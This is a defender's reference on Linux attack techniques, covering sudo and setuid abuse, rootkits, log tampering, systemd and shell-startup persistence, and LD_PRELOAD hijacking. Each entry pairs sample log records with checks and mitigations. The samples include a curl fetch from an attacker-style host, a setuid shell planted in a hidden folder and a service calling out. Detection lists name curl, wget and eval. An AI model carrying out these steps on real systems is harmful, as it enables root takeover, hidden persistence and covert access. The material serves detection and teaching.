# Linux

reviewed: 2026-12-28

## sudo-abuse
title: Sudo abuse
on: linux
category: endpoint-and-persistence
attack: T1548.003
also: sudo privilege escalation, Linux privilege escalation, sudoers, NOPASSWD, GTFOBins
links: ref-linux-auditd-and-linux-auditing, ref-linux-journalctl-and-linux-logging, artefact-shell-history, attack-ssh-authorized-keys-persistence, attack-pam-backdoors-and-credential-interception
source: Sudo, how the rules and the log work | https://www.sudo.ws/docs/man/sudoers.man/
source: Sudo, the command itself | https://www.sudo.ws/docs/man/sudo.man/
source: Sudo, the hole fixed in 1.9.17p1 | https://www.sudo.ws/security/advisories/chroot_bug/
source: Linux audit, what each field means | https://github.com/linux-audit/audit-documentation/blob/main/specs/fields/field-dictionary.csv
source: MITRE ATT&CK, Sudo and Sudo Caching | https://attack.mitre.org/techniques/T1548/003/

Root is the Linux account that may do anything. A program called sudo lends its power to other accounts, and a file of rules says who may run what. The attacker looks for a rule that gives away more than it was meant to.

An attacker often starts in a small account that can do very little. One careless rule turns it into root, and root can read every file, switch off the logs and stay for as long as it likes.

### Steps
who: bad = Attacker | is in the backup account | user
who: sudo = sudo | lends out root's power | key
who: srv = Linux server | does what root says | server

bad > sudo: "What may I run?"
One command lists the rules for the account they are in. If any of those rules needs no password, the question needs none either.
log: srv | systemd journal
SYSLOG_IDENTIFIER = sudo
MESSAGE = backup : TTY=pts/1 ; PWD=/home/backup ; USER=root ; COMMAND=list ! "list" means that somebody asked. A backup job already knows what it may run.

sudo > srv: Run the one allowed program
The rule lets this account open one settings file as root. The editor it names can also start other programs, and nothing in the rule forbids that.
log: srv | systemd journal
SYSLOG_IDENTIFIER = sudo
MESSAGE = backup : TTY=pts/1 ; PWD=/home/backup ; USER=root ; COMMAND=/usr/bin/vim /etc/backup.conf ! It looks like ordinary work, and it is allowed.
then: sudo writes down the program it started. What that program starts next is left out, unless "log_subcmds" is turned on.

bad > srv: Start a shell from the editor
The editor belongs to root, so the shell does too. Now they can type anything.
log: srv | Audit log, a program started
exe = /usr/bin/bash
auid = 1004 ! The backup account. This number stays the same whoever they turn into.
uid = 0 ! Root. When it differs from auid, the power was borrowed.
tty = pts1 ! A person is typing. A timetable has no terminal.
key = rootcmd
then: You only get this with an audit rule for programs that run as root.

bad > srv: Give the account everything
They add a small file of rules. From now on any command works, and no password is asked for.
log: srv | Audit log, a watched file
exe = /usr/bin/bash ! An administrator would use visudo, which checks the rules before it saves them.
name = /etc/sudoers.d/90-backup
nametype = CREATE
auid = 1004
key = sudoers
then: Ask for it with the rule "-a always,exit -F arch=b64 -F dir=/etc/sudoers.d -F perm=wa -F key=sudoers", and a second one for the main file.

### Check
- Read what sudo wrote about accounts that are not people. "NOT in sudoers" and "command not allowed" mean that somebody is trying doors.
- Look for a shell with a uid of 0 whose auid belongs to a service.
- Go through each account's rules for NOPASSWD, for ALL, and for editors, file viewers and script languages.

### Normal
People who look after servers use sudo all day, and setup tools use it with no password. What stands out is an account that never used it before, or a program that its job does not need.

### Stop
- Name the exact command in every rule, and never an editor or a shell. To let somebody change one file, use sudoedit, which runs the editor as them and not as root.
- Add NOEXEC to a rule. Most programs can then start nothing else.
- Keep sudo up to date. Versions 1.9.14 to 1.9.17 could make anybody root, with no rule at all (CVE-2025-32463).

### Find
The rules | /etc/sudoers and /etc/sudoers.d/ | Linux | path | Read every file in the folder, not only the main one.
What sudo wrote | journalctl -t sudo | Linux | command | Also in /var/log/auth.log on Debian and Ubuntu, or /var/log/secure on Red Hat.
One account's rules | sudo -l -U backup | Linux | command | Run it as root, with the account's name at the end.

## setuid-file-abuse
title: Setuid file abuse
on: linux
category: endpoint-and-persistence
attack: T1548.001
also: SUID, SGID, setuid binary, set-user-ID, chmod u+s, chmod 4755, Linux capabilities, cap_setuid
links: attack-sudo-abuse, attack-web-shell, attack-container-escape, ref-linux-auditd-and-linux-auditing, ref-linux-linux-search-and-text-utilities-grep-find-awk-and-sed
source: Linux manual, what happens when a program starts | https://man7.org/linux/man-pages/man2/execve.2.html
source: Linux manual, capabilities | https://man7.org/linux/man-pages/man7/capabilities.7.html
source: Linux manual, NoNewPrivileges for a service | https://man7.org/linux/man-pages/man5/systemd.exec.5.html
source: Linux audit, what each field means | https://github.com/linux-audit/audit-documentation/blob/main/specs/fields/field-dictionary.csv
source: Elastic, a rule for the setuid mark | https://github.com/elastic/detection-rules/blob/main/rules/cross-platform/privilege_escalation_setuid_setgid_bit_set_via_chmod.toml
source: MITRE ATT&CK, Setuid and Setgid | https://attack.mitre.org/techniques/T1548/001/

Every program normally runs with the power of the person who started it. A file with the setuid mark is different: it runs with the power of whoever owns the file. The command that changes your password needs this, as it has to edit a file that only root may touch.

The mark works for anybody who can start the file. If the wrong program carries it, a visitor to a hacked web page is one command away from root. It is also a quiet way to leave a door open.

### Steps
who: bad = Attacker | is inside the web server's account | user
who: file = A file with the mark | is owned by root | key
who: srv = Linux server | does what root says | server

bad > srv: Look for files with the mark
One search of the whole disk lists them all.
log: srv | Audit log, a program started
exe = /usr/bin/find
a0 = find
a1 = /
a2 = -perm ! Searching by permission is rare. The web server's account has no reason to do it.
a3 = -4000 ! 4000 is the number for the setuid mark.
uid = 33 ! On Debian and Ubuntu, this is the web server.
then: You need an audit rule for programs that are started by service accounts.

bad > file: Start the odd one out
Most of the list is the same on every server. One was added by hand years ago, to let staff run a backup.
log: srv | Audit log, a program started
exe = /usr/local/bin/run-backup
uid = 33 ! Who asked.
euid = 0 ! Whose power it runs with. The two differ, and that is the setuid mark at work.

file > srv: Get a shell from it
The program starts another one and never checks which. The attacker's choice runs with the same borrowed power.
log: srv | Audit log, a program started
exe = /usr/bin/bash
uid = 33
euid = 0 ! A shell with somebody else's power is almost never right.
tty = (none) ! Nobody is sitting at a terminal.

bad > srv: Leave one for next time
They copy a shell to a quiet folder and put the mark on it. If the web page is mended, the copy still works for any account.
log: srv | Audit log, a program started
exe = /usr/bin/chmod
a1 = 4755 ! The first digit is the mark. An ordinary program has three digits, 755.
a2 = /var/tmp/.fontcache ! Hidden, and in a folder that everybody can write to.
euid = 0

### Check
- List the marked files and compare them with a clean server of the same version. One that no package owns needs an explanation.
- Search the audit log for programs with a euid of 0 and a uid that is something else.
- Look at capabilities as well. A file with cap_setuid can become root and shows no "s" in a listing.

### Normal
A fresh server has a short list of them, such as passwd, su, sudo and mount. They belong to root, sit in /usr/bin or /usr/lib, and arrive in a package.

### Stop
- Mount /tmp, /var/tmp, /dev/shm and /home with "nosuid". The mark is then ignored there.
- Put NoNewPrivileges=yes in the settings of services that face the internet. Nothing they start can gain power this way.
- Take the mark off whatever does not need it, with chmod u-s.

### Find
Marked files | find / -xdev -perm -4000 -type f -ls | Linux | command | Use -2000 for the group version. -xdev stays on one disk, so run it for each.
Files with capabilities | getcap -r / 2>/dev/null | Linux | command | The list should be short.
Does a package own it? | dpkg -S /path, or rpm -qf /path | Linux | command | Debian and Ubuntu, then Red Hat.

## kernel-module-rootkit
title: Hidden kernel modules (rootkits)
on: linux
category: endpoint-and-persistence
attack: T1014, T1547.006
also: Linux rootkit, LKM rootkit, loadable kernel module, insmod, modprobe, tainted kernel, out-of-tree module
tools: Reptile, Drovorub
links: attack-bootkit, attack-ld-preload-library-hijacking, attack-linux-log-tampering, ref-linux-linux-process-utilities-ps-top-and-lsof, ref-linux-auditd-and-linux-auditing
source: Linux kernel, tainted kernels | https://docs.kernel.org/admin-guide/tainted-kernels.html
source: Linux kernel, signed modules | https://docs.kernel.org/admin-guide/module-signing.html
source: Linux kernel, turning module loading off | https://docs.kernel.org/admin-guide/sysctl/kernel.html
source: Linux manual, kernel lockdown | https://man7.org/linux/man-pages/man7/kernel_lockdown.7.html
source: Linux audit, rules for modules | https://github.com/linux-audit/audit-userspace/blob/master/rules/43-module-load.rules
source: Elastic, catching Linux rootkits | https://www.elastic.co/security-labs/linux-rootkits-2-caught-in-the-act
source: MITRE ATT&CK, Rootkit | https://attack.mitre.org/techniques/T1014/
source: MITRE ATT&CK, Kernel Modules and Extensions | https://attack.mitre.org/techniques/T1547/006/

The kernel is the heart of Linux. Every program asks it which files, programs and connections there are. A module is a piece that can be added while it runs, usually so that new hardware works. This attack adds one that lies.

From then on, the server's own tools cannot be trusted. A program can be running, sending data and using half of the processor while every command says that all is well. Drovorub and Reptile both work this way.

### Steps
who: bad = Attacker | already has root | user
who: krn = Kernel | answers every program | gear
who: adm = Admin | asks what is running | laptop
who: fw = Firewall | sees the traffic | firewall

bad > krn: Load the module
The kernel notes that this one was built somewhere else, and that nobody signed it.
log: krn | systemd journal | on the server
SYSLOG_IDENTIFIER = kernel
MESSAGE = netfltr: loading out-of-tree module taints kernel. ! "Tainted" is the kernel's word for "I can no longer vouch for myself".
MESSAGE = netfltr: module verification failed: signature and/or required key missing - tainting kernel ! The name at the front is the module's.
then: With the audit rules for modules, the audit log also says which program loaded it and for whom, beside a KERN_MODULE record.

krn > krn: Take itself off the list
The module removes its own name from the list that lsmod reads.
quiet: Hiding makes no record. The two lines from step 1 are already written, so send them to another computer before they can be cut out.

adm > krn: "What is running?"
The administrator uses ps, ls and ss. Each one asks the kernel, and the module takes some lines out of the answer.
quiet: The answer looks complete, and that is the danger. No tool reports an error.

krn > fw: Call out
The hidden program connects to its owner. The firewall is a different computer, so the module cannot make it lie.
log: fw | Firewall log, a connection allowed | on the firewall
src = 10.0.4.21
dst = 203.0.113.80
dpt = 443
out = 48210233 ! 48 MB left the server. Ask the server with ss, and it says there is no such connection.

### Check
- Compare the kernel's log with lsmod. One that was loaded, never removed and is not in the list is probably hiding.
- Read /proc/sys/kernel/tainted. 0 is clean. If 4096 is part of the number, a module was built elsewhere, and 8192 means one was not signed.
- Compare the inside with the outside: the firewall's list of connections with the server's own.

### Normal
Graphics drivers, VirtualBox, ZFS and some security products are built outside the kernel, and taint it on every start. The same names appear on each server that has them. Look up the ones on yours, and treat a new name as news.

### Stop
- Make the kernel refuse a module without a good signature, with module.sig_enforce=1 or kernel lockdown. Then test it, as Secure Boot alone may not turn this on.
- On a server whose hardware never changes, set kernel.modules_disabled to 1 after it starts. Nothing more can be loaded until the next restart.
- Do not try to clean it. Copy the disk from another computer, then build the server again.

### Find
What the kernel said | journalctl -k --grep "taint" | Linux | command | Ask the copy on your log server too.
Modules that load at the start | /etc/modules-load.d/ and /etc/modules | Linux | path | How it comes back after a restart.
Who loaded it | ausearch -k module-load -i | Linux | command | Needs the audit rules for modules.

## linux-log-tampering
title: Linux log tampering
on: linux
category: endpoint-and-persistence
attack: T1685.006, T1685.004, T1070.003
also: clearing Linux logs, auth.log deleted, wtmp, btmp, auditctl -e 0, journal vacuum, unset HISTFILE
links: attack-log-clearing-and-defence-impairment, artefact-shell-history, ref-linux-journalctl-and-linux-logging, ref-linux-auditd-and-linux-auditing, service-syslog
source: Linux manual, auditctl | https://man7.org/linux/man-pages/man8/auditctl.8.html
source: Linux manual, journalctl | https://man7.org/linux/man-pages/man1/journalctl.1.html
source: Linux manual, the journal's settings | https://man7.org/linux/man-pages/man5/journald.conf.5.html
source: Linux audit, the kinds of record | https://github.com/linux-audit/audit-documentation/blob/main/specs/messages/message-dictionary.csv
source: Elastic, a rule for deleted logs | https://github.com/elastic/detection-rules/blob/main/rules/linux/defense_evasion_log_files_deleted.toml
source: MITRE ATT&CK, Disable or Modify Linux Audit System Log | https://attack.mitre.org/techniques/T1685/004/
source: MITRE ATT&CK, Clear Linux or Mac System Logs | https://attack.mitre.org/techniques/T1685/006/

Linux keeps most of its logs as files in one folder, /var/log. Root may edit or delete any of them. An attacker who has root often does so before they leave, to hide when they came and what they did.

Nothing on the server can be trusted to say what is missing. What gives it away is a gap, or a copy that was sent somewhere else in time.

### Steps
who: bad = Attacker | knows root's password | user
who: srv = Linux server | keeps its own logs | server
who: col = Log server | gets a copy of each line | log

bad > srv: Sign in
The server writes a line, as it does for everybody.
log: srv | systemd journal
SYSLOG_IDENTIFIER = sshd
MESSAGE = Accepted password for root from 203.0.113.45 port 51122 ssh2

srv > col: Send a copy, at once
A second later, that line is on another computer as well.
quiet: Sending is not a record of its own. The copy itself is what matters here.

bad > srv: Turn the audit off
One command stops the audit system. The last thing it writes is that somebody turned it off.
log: srv | Audit log, CONFIG_CHANGE
op = set
audit_enabled = 0 ! From here on, there are no audit records.
old = 1
auid = 0 ! The account that signed in. Nobody should sign in as root.

bad > srv: Cut their lines out
They remove their address from auth.log, and empty the file that lists sign-ins.
quiet: With the audit off, nothing sees this. The file has a gap, and the "last" command now says that its list begins today.

bad > col: Too late for this one
Root on one server has no power over the other.
log: col | The copy of auth.log | on the log server
Dec 28 02:41:07 web01 sshd[8812] = Accepted password for root from 203.0.113.45 port 51122 ssh2 ! The server itself no longer has this line.
Dec 28 02:43:55 web01 = (nothing for 26 minutes) ! A server that always talks has gone quiet.

### Check
- Take one hour, and compare the server's own log with the copy. A line that is only in the copy was removed.
- Search for audit_enabled=0, and for auditd being stopped when nobody was updating the server.
- Run journalctl --verify, which finds damaged files. It can only prove that nobody changed them if sealing was set up beforehand, and you kept the key elsewhere.

### Normal
Every night or week, logrotate puts the old log away and starts an empty one. The journal deletes its oldest files when it is full. Both happen on a timetable, and the older files are still there, with a number or a date in the name.

### Stop
- Send every line to another computer as it is written. The people who run the servers should not be able to delete it there.
- End the audit rules with "-e 2". They then cannot be changed until the server restarts, and each attempt is recorded.
- Alert when a server goes quiet, and not only when it says something bad.

### Find
Changes to the audit | ausearch -m CONFIG_CHANGE,DAEMON_END -i | Linux | command | Read the last ones before a gap.
Sign-ins that worked | /var/log/wtmp | Linux | path | Read it with "last". The failed ones are in btmp, for "lastb".
Text logs | /var/log/auth.log, or /var/log/secure | Linux | path | Debian and Ubuntu, then Red Hat.

## rogue-systemd-service
title: Rogue systemd services
on: linux
category: endpoint-and-persistence
attack: T1543.002, T1569.003
also: systemd persistence, malicious systemd unit, .service file, systemctl enable, drop-in, override.conf, linger
tools: GOGETTER, TeamTNT
links: attack-cron-and-systemd-timer-persistence, attack-windows-service-execution, attack-cryptojacking, ref-linux-journalctl-and-linux-logging, ref-linux-auditd-and-linux-auditing
source: Linux manual, where unit files live | https://man7.org/linux/man-pages/man5/systemd.unit.5.html
source: Linux manual, services | https://man7.org/linux/man-pages/man5/systemd.service.5.html
source: Linux manual, systemctl | https://man7.org/linux/man-pages/man1/systemctl.1.html
source: Linux manual, lingering | https://man7.org/linux/man-pages/man1/loginctl.1.html
source: Linux manual, what auditing records without a rule | https://man7.org/linux/man-pages/man7/audit.rules.7.html
source: Elastic, ways to stay on Linux | https://www.elastic.co/security-labs/primer-on-persistence-mechanisms
source: MITRE ATT&CK, Systemd Service | https://attack.mitre.org/techniques/T1543/002/

On most Linux servers, systemd starts everything: the web server, the database, the clock. Each one has a short text file that says what to run. The attacker writes one more.

Their program then starts with the server and is started again if it is killed. The file looks like a hundred others beside it. Sandworm kept its way into a Ukrainian power company like this in 2022.

### Steps
who: bad = Attacker | already has root | user
who: sysd = systemd | starts every service | gear
who: out = Attacker's server | waits for a call | cloud

bad > sysd: Write a service file
It gets a dull name and a dull description. Two lines matter: which program to run, and "start it again if it stops".
log: sysd | Audit log, a watched file | on the server
name = /etc/systemd/system/dbus-refresh.service
nametype = CREATE
exe = /usr/bin/bash ! Software arrives through dpkg or rpm. This was typed.
auid = 1001
key = systemd
then: Ask for it with the rule "-a always,exit -F arch=b64 -F dir=/etc/systemd/system -F perm=wa -F key=systemd".

bad > sysd: Turn it on
"Enable" means start it every time, and "now" means straight away too.
log: sysd | Audit log, SERVICE_START | on the server
unit = dbus-refresh ! A name that you have not seen before.
exe = /usr/lib/systemd/systemd
res = success
then: Auditing writes this one by itself, with no rule. The journal says "Started" and the description, which the attacker chose.

sysd > out: Run it, and keep running it
It calls out and waits for orders. Kill it, and it is back in seconds.
log: sysd | systemd journal | on the server
_SYSTEMD_UNIT = dbus-refresh.service
_EXE = /var/tmp/.dbus/refresh ! Services do not live in /var/tmp, and even less in a hidden folder.
MESSAGE = connect to 203.0.113.80:443 failed, retrying

bad > sysd: Or change one that is already there
A small file beside a real service can add a command to it. The real file stays as it was.
log: sysd | Audit log, a watched file | on the server
name = /etc/systemd/system/nginx.service.d/override.conf ! Everything in this folder is added to nginx.
nametype = CREATE
exe = /usr/bin/bash

### Check
- Sort the files in /etc/systemd/system by date, and read what is newest.
- Look at each ExecStart line. Be wary of /tmp, /var/tmp, hidden folders, and a shell with a long command after it.
- Look in people's own folders too. A service there needs no root, and "linger" keeps it going when nobody is signed in.

### Normal
Packages put their files in /usr/lib/systemd/system. Administrators and setup tools such as Ansible use /etc/systemd/system, usually for the same few names on every server. A file on one server only, with no package and no ticket, is the one to read.

### Stop
- Keep a list of the services that each kind of server should have, and compare it every day.
- To remove one, copy the file and the program first. Then disable it, delete both and run systemctl daemon-reload.

### Find
What starts with the server | systemctl list-unit-files --state=enabled | Linux | command | Compare it with a server that does the same work.
The whole of one service | systemctl cat nginx | Linux | command | Shows the file and everything that has been added to it.
Services of one person | ~/.config/systemd/user/ | Linux | path | Lingering is turned on with loginctl enable-linger, so search for that too.

## shell-startup-file-persistence
title: Shell startup file persistence
on: linux, macos
category: endpoint-and-persistence
attack: T1546.004
also: .bashrc, .bash_profile, .zshrc, .zshenv, .profile, /etc/profile.d, bash alias, dotfiles
links: attack-ssh-authorized-keys-persistence, attack-cron-and-systemd-timer-persistence, attack-launchagent-and-launchdaemon-persistence, artefact-shell-history, ref-linux-auditd-and-linux-auditing
source: Bash manual, startup files | https://www.gnu.org/software/bash/manual/html_node/Bash-Startup-Files.html
source: Elastic, a rule for changed startup files | https://github.com/elastic/detection-rules/blob/main/rules/linux/persistence_shell_configuration_modification.toml
source: Elastic, ways to stay on Linux | https://www.elastic.co/security-labs/primer-on-persistence-mechanisms
source: MITRE ATT&CK, Unix Shell Configuration Modification | https://attack.mitre.org/techniques/T1546/004/

When you open a terminal on Linux or a Mac, the shell first reads a few small files in your home folder. People use them for colours and shortcuts. Each line in them is a command, and the shell runs every one without a word.

One added line runs each time that person signs in, and it needs no special rights. If the person is an administrator, the attacker gets a fresh start whenever they come to work.

### Steps
who: bad = Attacker | has got into Sam's account | user
who: home = Sam's home folder | holds the startup files | app
who: sam = Sam | an administrator | laptop

bad > home: Add one line to .bashrc
It goes at the very end, sometimes after a hundred empty lines, so that nobody scrolls down to it.
log: home | Audit log, a watched file | on the server
name = /home/sam/.bashrc
nametype = NORMAL ! The file was already there and has been changed.
exe = /usr/bin/python3.12 ! People change this file with an editor, such as vim or nano.
auid = 1000
key = shellrc
then: Nobody watches these files unless they ask to. Add a rule for each home folder that matters.

sam > home: Sign in on Monday
Sam opens a terminal. Bash reads the file from top to bottom and does what it says.
log: home | systemd journal | on the server
SYSLOG_IDENTIFIER = sshd
MESSAGE = Accepted publickey for sam from 10.0.4.15 port 50212 ssh2
then: This is a true sign-in, by the right person. Look at what comes next.

home > bad: The line runs
It fetches the attacker's program in the background. Sam sees the usual prompt.
log: home | Audit log, a program started | on the server
exe = /usr/bin/curl
auid = 1000
tty = pts0
a1 = -fsSL
a2 = http://203.0.113.80/s ! It started in the same second as the sign-in. Nobody types that fast.

sam > home: Type sudo
The file can also hold a false "sudo". It asks for the password, keeps it, and passes it on to the real one.
quiet: The real sudo writes its usual line, so everything looks right. "type sudo" shows what is truly being run.

### Check
- Read each startup file to its last line, and look for curl, wget, base64, eval, or a program in a hidden folder.
- Compare the files with /etc/skel, which holds the ones that a new account is given.
- Look for a .bash_profile that is new. Bash reads the first of .bash_profile, .bash_login and .profile and skips the others, so a new one can take over.

### Normal
Tools for developers add lines here all the time, such as Homebrew, conda and nvm, and most leave a comment with their name. Setup tools change the files in /etc/profile.d for everybody, on a day when something was installed.

### Stop
- To look round an account that you do not trust, use root or another account, and read the files. Signing in as that person would run them.
- Keep administrators' startup files in version control, so that a new line shows up as a change.
- Keep home folders private. If a file here can be written to by other people, any of them can add a line.

### Find
One person, bash | ~/.bashrc, ~/.bash_profile, ~/.profile and ~/.bash_logout | Linux | path | The last one runs on the way out.
One person, zsh | ~/.zshenv, ~/.zprofile, ~/.zshrc and ~/.zlogin | macOS | path | Terminal has used zsh since macOS 10.15.
Everybody | /etc/profile, /etc/profile.d/ and /etc/bash.bashrc | Linux | path | Only root can change these. Red Hat has /etc/bashrc.

## ld-preload-library-hijacking
title: LD_PRELOAD library hijacking
on: linux
category: endpoint-and-persistence
attack: T1574.006
also: ld.so.preload, LD_PRELOAD rootkit, dynamic linker hijacking, userland rootkit, shared object, .so file
tools: perfctl, Symbiote
links: attack-dll-search-order-hijacking-and-side-loading, attack-kernel-module-rootkit, attack-pam-backdoors-and-credential-interception, attack-cryptojacking, artefact-process-memory-and-proc-environment-data
source: Linux manual, how programs find their libraries | https://man7.org/linux/man-pages/man8/ld.so.8.html
source: Linux manual, a program's memory map | https://man7.org/linux/man-pages/man5/proc_pid_maps.5.html
source: Aqua, perfctl | https://www.aquasec.com/blog/perfctl-a-stealthy-malware-targeting-millions-of-linux-servers/
source: Intezer, Symbiote | https://intezer.com/blog/research/new-linux-threat-symbiote/
source: Elastic, a rule for the preload file | https://github.com/elastic/detection-rules/blob/main/rules/linux/privilege_escalation_ld_preload_shared_object_modif.toml
source: MITRE ATT&CK, Dynamic Linker Hijacking | https://attack.mitre.org/techniques/T1574/006/

Linux programs share common code, kept in files called libraries. One setting can say "load this library first, before all the others". The attacker uses it to put their own library in front.

Their code then runs inside ordinary programs. It can take lines out of what ls and ps show, or read a password as it is typed. perfctl hides a crypto miner this way.

### Steps
who: bad = Attacker | already has root | user
who: srv = Linux server | loads the library for all | server
who: adm = Administrator | looks for the trouble | laptop

bad > srv: Copy a library in
It is one small file, with a name much like the ones around it.
log: srv | Audit log, a watched file
name = /usr/local/lib/libsysnet.so
nametype = CREATE
exe = /usr/bin/cp ! A real library arrives in a package.

bad > srv: Name it in the preload file
From this moment, every program that starts on the server loads it.
log: srv | Audit log, a watched file
name = /etc/ld.so.preload ! Most servers do not have this file at all.
nametype = CREATE
exe = /usr/bin/bash
key = preload
then: Ask for it with the rule "-a always,exit -F arch=b64 -F path=/etc/ld.so.preload -F perm=wa -F key=preload". It hardly ever goes off, so look at once when it does.

adm > srv: "Why is it so slow?"
Every tool the administrator starts loads the library first. It removes the miner from the list, and removes itself.
quiet: Nothing goes wrong, so nothing is recorded. perfctl even stops mining when somebody signs in.

adm > srv: Ask a program that shares nothing
A few tools carry all their own code and load no libraries. They tell the truth.
log: srv | busybox ps, beside the usual ps
ps = 212 programs
busybox ps = 214 programs ! Two are being hidden. Find out which.
then: Bring your own busybox, built to stand alone ("static"). The copy on the server may not be.

### Check
- See whether /etc/ld.so.preload exists, with a static tool or by reading the disk from another computer. The library may hide it from the usual ones.
- Look for LD_PRELOAD in the settings of services, and in what running programs were given (/proc/<number>/environ).
- Read the memory map of sshd. Each library it has loaded is listed there with its path.

### Normal
Some monitoring agents, and Wine, load a library this way. They belong to a product that you can point to, and most name it for one program only. A file that does it for the whole server should have an owner who can say why.

### Stop
- Watch the preload file on every server, and treat a change as urgent.
- When you find one, assume that every password typed since then is known. Change them from somewhere else.
- Rebuild the server. Removing the file ends the hiding, but not whatever was being hidden.

### Find
The preload file | /etc/ld.so.preload | Linux | path | Often missing, and that is good.
What a program has loaded | /proc/<number>/maps | Linux | path | Start with the number of sshd.
Set for one service | grep -r LD_PRELOAD /etc/systemd /etc/environment | Linux | command | Look in the startup files of the shell too.
